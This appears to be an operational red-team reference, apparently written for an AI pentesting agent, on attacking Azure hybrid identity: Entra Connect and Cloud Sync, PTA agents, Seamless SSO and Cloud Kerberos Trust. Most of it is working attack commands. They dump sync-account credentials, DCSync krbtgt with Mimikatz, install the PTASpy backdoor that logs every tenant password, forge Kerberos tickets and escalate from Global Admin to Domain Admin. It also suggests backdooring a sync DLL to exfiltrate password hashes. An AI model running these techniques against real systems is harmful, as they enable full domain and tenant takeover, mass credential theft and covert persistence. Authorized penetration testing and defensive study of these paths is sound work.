
# Cloud Azure Hybrid Identity — AD & Entra ID Bridge

ADFS (in full: `ad-methodology`, `skill_ref('ad-methodology', 'trusts')`), Exchange Hybrid, AADDS & Arc → `references/hybrid-tokens-exchange-arc.md`; PRT, cookies, certificates, cached tokens → `references/endpoint-tokens-prt.md`.

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
this spans two trust domains (on-prem AD and Entra ID) and compromising the bridge
frequently means compromising both — confirm which side(s) are authorized before a
technique that pivots AD→Entra or Entra→AD puts you in a directory outside the ROE.

## Identity Synchronization Engine (Connect Sync & Cloud Sync)

The sync engine creates the bridge: an on-prem agent (older **Entra Connect
Sync**, or its modern replacement **Entra Cloud Sync**) replicates AD objects
into Entra ID, optionally with password hash sync and writeback in both
directions. The sync account typically holds **DCSync rights on the on-prem
AD** (full domain compromise) and can write into Entra ID.

**Connect Sync (the older mechanism).** Creates `MSOL_<id>` in on-prem AD
(Directory Synchronization Accounts role → DCSync rights) and, since early
2025, the Entra ID service principal `ConnectSyncProvisioning_ConnectSync_
<id>` (replacing the older `Sync_*` cloud user, which may still exist in
older tenants). If password writeback is enabled, the `MSOL_*` account also
gets rights to reset **any AD user's password**, including users with high
privilege who simply lack the `adminCount=1` attribute (DNSAdmins members,
users who created GPOs via Group Policy Creator Owners, Cert Publishers
members, or anyone assigned privilege directly rather than via a protected
group).

```powershell
# Find the sync accounts on a domain controller
Get-ADUser -Filter "samAccountName -like 'MSOL_*'" -Properties * | select SamAccountName,Description
Get-ADServiceAccount -Filter "SamAccountName -like 'ADSyncMSA*'"
Get-ADUser -Filter "samAccountName -like 'Sync_*'" -Properties *   # legacy, may still exist

# Confirm sync config from the Entra ID side
az rest --url "https://graph.microsoft.com/v1.0/directory/onPremisesSynchronization"
```

The `MSOL_*`/legacy `Sync_*` credentials live in a SQL database on the
Connect Sync server itself, DPAPI-encrypted:

```powershell
# On the Connect Sync server: C:\Program Files\Microsoft Azure AD Sync\Data\ADSync.mdf
# Query: SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent;

Install-Module -Name AADInternals -RequiredVersion 0.9.0
Import-Module AADInternals
Get-AADIntSyncCredentials   # decrypts and dumps the stored credentials directly

# Or offline, against a copied .mdf, from Linux (adconnectdump.py, modifyuser.py and partialtofulltgt.py on this page
# are not in the image: operator-provisioned; absent: hand back):
python3 adconnectdump.py [domain.local]/administrator:<password>@<dc-ip>
```

With the `MSOL_*` credential in hand, DCSync the on-prem domain:

```powershell
runas /netonly /user:domain.local\MSOL_123123123123 cmd
Invoke-Mimikatz -Command '"lsadump::dcsync /user:domain\krbtgt /domain:domain.local /dc:dc.domain.local"'
```

If only the modern `ConnectSyncProvisioning_ConnectSync_<id>` service
principal exists (no `Sync_*` user), its certificate is stored on the sync
server and reachable by stealing the token of the `miiserver` process —
tooling: [SharpECUtils](https://github.com/hotnops/ECUtilities). A service
principal can always issue itself new certificates, so recovering this one
is both an access primitive and a durable persistence mechanism.

**Cloud Sync (the current mechanism).** Creates the on-prem gMSA
`provAgentgMSA` (`pGMSA_<id>$`) with **DCSync rights** — same blast radius
as `MSOL_*` above, different account. Its password is a standard gMSA
managed password, recoverable via a Pass-the-Hash against the DC computer
account (which can always read gMSA passwords) or by adding yourself to
its `PrincipalsAllowedToRetrieveManagedPassword`:

```powershell
Get-ADServiceAccount -Identity pGMSA_<id>$ -Properties * | select PrincipalsAllowedToRetrieveManagedPassword

# Read + decode the managed password (needs DSInternals)
$blob = (Get-ADServiceAccount -Identity pGMSA_<id>$ -Properties msDS-ManagedPassword).'msDS-ManagedPassword'
$decoded = ConvertFrom-ADManagedPasswordBlob $blob
ConvertTo-NTHash -Password $decoded.SecureCurrentPassword
```

The simplest AD→Entra pivot with either sync engine running doesn't even
need the sync account: compromise, create, or reset any AD user that's in
scope for sync, wait a couple of minutes, and log into Entra ID with it.
Entra→AD requires password writeback (Connect Sync only) or groups
writeback; note also that dynamic-group rules synced from AD attributes
are a common way privilege ends up on a synced account without anyone
directly assigning it — see `references/ca-device-bypass.md` § Dynamic Groups Abuse.

**Persistence.** Backdoor `Microsoft.Online.Passwordsynchronisation.dll`
(via dnSpy) on the sync server so the password-hash-generation routine
exfiltrates every synchronized user's password hash on an ongoing basis —
the DLL keeps functioning normally.

## Pass-Through Authentication (PTA) agent abuse

PTA is the alternative to password-hash sync: identities are synced but
passwords never leave AD. Instead, an on-prem **PTA agent** pulls
credential-validation requests off a queue in Entra ID, checks them
against AD directly, and reports back. Whoever controls that agent
controls authentication decisions for the whole tenant.

```powershell
# Confirm the agent is installed/running
Get-Service -Name "AzureADConnectAuthenticationAgent"

# From Entra ID: enumerate registered PTA agents and their host machine
az rest --url 'https://graph.microsoft.com/beta/onPremisesPublishingProfiles/authentication/agentGroups?$expand=agents'
```

With admin access to the server running the agent, install a backdoor
(AADInternals' `PTASpy`) that (a) logs **every password submitted tenant-
wide, in clear text**, and (b) **validates any password for any user**:

```powershell
Install-Module AADInternals -RequiredVersion 0.9.3
Import-Module AADInternals
Install-AADIntPTASpy          # injects PTASpy.dll into the agent process, logs to C:\PTASpy
Get-AADIntPTASpyLog -DecodePasswords
Remove-AADIntPTASpy           # backdoor doesn't survive an agent-service restart — reinstall as needed
```

A Global Admin can also **register a brand-new PTA agent** from the cloud
side (no on-prem admin access needed at that point) and repeat the same
backdoor — a durable persistence path once GA is held.

## Seamless SSO

Where PTA/PHS handle *validating* a password, Seamless SSO handles **not
asking for one** on a domain-joined device — it's Kerberos-based, and the
mechanism creates a computer account **`AZUREADSSOACC$`** in on-prem AD
whose password Entra ID also holds (sent once, in clear text, at setup
time, and **it never rotates**). Entra ID exposes a Kerberos-accepting
endpoint (`autologon.microsoftazuread-sso.com`); a domain-joined browser
forwards a ticket there and gets logged into Entra ID with no password
prompt.

A TGT/TGS for a synced user — by any means — reaches Entra ID as them. Any
of the following gets you in via [SeamlessPass](https://github.com/Malcrove/SeamlessPass):

```bash
seamlesspass -tenant corp.com -domain corp.local -dc dc.corp.local -tgt <base64_TGT>
seamlesspass -tenant corp.com -tgs user_tgs.ccache
seamlesspass -tenant corp.com -domain corp.local -dc dc.corp.local -username user -ntlm <hash>
# With the AZUREADSSOACC$ hash itself, impersonate ANY synced user by SID:
seamlesspass -tenant corp.com -adssoacc-ntlm <hash> -user-sid <target-user-SID>
```

`AZUREADSSOACC$`'s hash never changes; having it means forging tickets for
arbitrary on-prem-synced users indefinitely:

```powershell
Invoke-Mimikatz -Command '"lsadump::dcsync /user:domain\azureadssoacc$"'
# or via DSInternals against a dumped ntds.dit — see ad-methodology for NTDS extraction mechanics

# Forge a silver ticket for the target service and pass it straight to Azure
Invoke-Mimikatz -Command '"kerberos::golden /user:onpremadmin /sid:<domain-SID> /id:500 /domain:domain.local /rc4:<azureadssoacc-hash> /target:autologon.microsoftazuread-sso.com /service:HTTP /ptt"'
```

This does **not** bypass MFA if the target user has it enabled.

**No `AZUREADSSOACC$` hash yet, but you have write access to the
account's delegation settings?** Resource-Based Constrained Delegation
gets there without it: create a computer account (any user can, while
`MachineAccountQuota > 0`), grant it delegation rights onto
`AZUREADSSOACC$`, then request a forged service ticket for any target
user and use it exactly like the golden-ticket path above:

```bash
addcomputer.py CONTOSO/bob:'P@ssw0rd!' -dc-ip <dc-ip> -computer-name 'ATTACKBOX$' -computer-pass S3cureP@ss
rbcd.py -delegate-from 'ATTACKBOX$' -delegate-to 'AZUREADSSOACC$' -action write -dc-ip <dc-ip> CONTOSO/bob:'P@ssw0rd!'
getST.py -dc-ip <dc-ip> -spn HTTP/autologon.microsoftazuread-sso.com \
  -impersonate alice DOMAIN/ATTACKBOX$ -hashes :<attackbox-hash>
```

## Cloud Kerberos Trust (Entra ID → AD)

The reverse direction of Seamless SSO: on-prem AD is configured to **trust
Entra ID** to issue Kerberos tickets, via a Read-Only-DC-like computer
object (`AzureADKerberos$`) and a secondary krbtgt
(`krbtgt_AzureAD`) whose keys Entra ID holds. By default this only issues
"partial" TGTs for ordinary users — high-privilege groups (Domain Admins,
Enterprise Admins) are explicitly denied by the RODC policy. **The abuse
is that the deny-list only covers accounts already known to be
privileged**, and a Global Admin can retarget it:

1. Get an access token Entra ID's sync API accepts, as Global/Hybrid Identity
   Admin. The published route uses the Azure AD Graph audience:
   `roadtx gettokens -u <GA-UPN> -p <pass> -r aadgraph` (`interactiveauth` for
   MFA). The sync API is a different service from the retired Azure AD Graph
   (`references/m365.md`) that took the same audience, so test it:
   request the token, and the sync API's answer in step 2 settles it. In April
   2025 the sync API also took a token for its own application,
   `6bf85cfa-ac8a-4be5-b5de-425a0d0dc016` (`ADSynchronization.ReadWrite.All`),
   but `modifyuser.py` refuses any audience other than Azure AD Graph before
   sending. If neither token is issued or accepted, the path is closed and
   that is the result.
2. Under `state-change`, on a hybrid test user whose current SID and SAM name
   you recorded first: use the sync API — not the regular Graph API, which blocks this — to
   overwrite a **hybrid user's** `onPremisesSecurityIdentifier` and
   `onPremisesSAMAccountName` to match a **high-privilege on-prem account
   that isn't itself synced and isn't in the RODC deny-list** — the
   primary target is the `MSOL_*` sync account itself (DCSync rights,
   rarely a member of a protected group).
   ```bash
   # reads the token from .roadtools_auth; -u would rewrite the user's UPN, leave it out
   python3 modifyuser.py -a <user-ImmutableID> -sid <MSOL-account-SID> -sam <MSOL-SAMAccountName>
   ```
   Undo: the same command with the recorded SID and SAM name (request the
   step 1 token again), then `roadtx device -a delete -c <dev>.pem -k <dev>.key`
   for a device joined for step 3.
3. Sign in as that hybrid user to request the PRT/Cloud Kerberos material using
   `roadtx prt`, not a separate `getprt` command. Prerequisites are an authorized
   registered device certificate/private key (`--cert-pem` + `--key-pem`, or
   `--cert-pfx`), its transport key if distinct, and supported user authentication
   (credentials, refresh token or another method documented by `roadtx prt --help`).
   Cloud Kerberos Trust and the required hybrid-user configuration must be present;
   verify that the response actually contains the partial TGT before continuing.
4. Present the partial TGT to a real on-prem DC to exchange it for a
   **full TGT**, and — because the `KERB-KEY-LIST-REQ` extension is
   included automatically — the target account's **NTLM hash comes back
   in the same response**:
   ```bash
   python3 partialtofulltgt.py <DOMAIN>/<MSOL-SAMAccountName> -f roadtx.prt -dc-ip <dc-ip>   # prints the hash, saves <MSOL-SAMAccountName>.ccache
   ```
5. You now hold the `MSOL_*` account's credential material. DCSync the
   domain (`secretsdump.py -hashes :<hash> 'DOMAIN/MSOL_xxx@<dc-ip>'
   -just-dc-user krbtgt`) for the KRBTGT hash and full Domain Admin-equivalent
   reach.

Net effect: **Global Admin in Entra ID → Domain Admin in on-prem AD**,
even for accounts that were never cloud-synced, given sync-API access, a
hybrid user with a registered device, and network reach to a DC.
[Tools](https://github.com/dirkjanm/ROADtools_hybrid).
